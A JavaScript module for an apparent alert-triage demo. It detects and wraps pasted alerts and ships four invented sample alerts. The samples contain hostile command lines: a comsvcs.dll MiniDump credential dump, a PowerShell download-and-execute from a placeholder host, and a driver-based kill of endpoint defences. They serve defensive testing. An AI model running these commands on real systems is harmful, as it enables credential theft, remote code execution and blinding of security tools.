// An alert to triage, where an analyst's work starts: pasted into the box, or one of the
// samples. It goes to the model as a question, "Triage this alert:" then the alert as it was
// pasted, so every check reads it as it reads any question, and the playbook search matches
// its process names, event ids and fields as they are.

export const ALERT_LEAD = 'Triage this alert:'

// A paste that reads as an alert or a log rather than a question: a JSON or XML record, or
// several lines whose first isn't a question.
export function looksLikeAlert(text) {
  const t = text.trim()
  if (!t || t.startsWith(ALERT_LEAD)) return false
  if (/^[{[<]/.test(t)) return true
  const lines = t.split('\n').filter((l) => l.trim())
  return lines.length >= 2 && !/\?\s*$/.test(lines[0])
}

export const asAlert = (text) => `${ALERT_LEAD}\n${text.trim()}`

// The alert in a question that asks to triage one: its first line names it, and the whole of
// it is shown as it was pasted.
export function alertOf(question = '') {
  if (!question.startsWith(`${ALERT_LEAD}\n`)) return null
  const body = question.slice(ALERT_LEAD.length + 1)
  const first = body.split('\n').find((l) => l.trim())?.trim() ?? ''
  return { body, name: first.length > 90 ? `${first.slice(0, 89)}…` : first }
}

// What a question is called where there's room for one line: an alert by its first line.
export function titleOf(question = '') {
  const alert = alertOf(question)
  return alert ? `Alert: ${alert.name}` : question
}

// Sample alerts, made up for the demo: documentation addresses, example domains, and hosts and
// users that don't exist. Each one run against the demo endpoint lands on the playbook for it.
export const SAMPLE_ALERTS = [
  {
    text: [
      'Sysmon Event ID 1, process creation',
      'Host: WS-0142  User: CORP\\j.doe',
      'Image: C:\\Windows\\System32\\rundll32.exe',
      'CommandLine: rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\out.dmp full',
      'ParentImage: C:\\Windows\\System32\\cmd.exe',
    ].join('\n'),
  },
  {
    text: [
      'Entra ID sign-in, then a device registration',
      'SigninLogs: UserPrincipalName=a.lee@contoso.example AuthenticationProtocol=deviceCode AppDisplayName="Microsoft Authentication Broker" IPAddress=203.0.113.45',
      'AuditLogs, 4 minutes later: OperationName="Add device" TargetResources.displayName=MH-4F2A9C1E7B3D8A60 InitiatedBy=a.lee@contoso.example',
    ].join('\n'),
  },
  {
    text: [
      'EDR alert: vulnerable driver loaded, then the EDR sensor stopped',
      'Host: SRV-FILE02',
      'Driver loaded: C:\\Windows\\Temp\\RTCore64.sys as service "rtcore"',
      'Within 30 seconds: MsMpEng.exe and the EDR sensor process were terminated',
      'Parent process: C:\\ProgramData\\upd\\svc.exe, unsigned',
    ].join('\n'),
  },
  {
    text: [
      'EDR alert: command run from the Windows Run dialog',
      'Host: WS-0388  User: CORP\\m.kim',
      'explorer.exe started powershell.exe -w h -nop -c "iwr hxxps://cdn-verify.example/c.ps1 | iex"',
      'RunMRU entry ends with: # Verify you are human - ID 8812',
      'The browser had captcha-check.example open just before',
    ].join('\n'),
  },
]
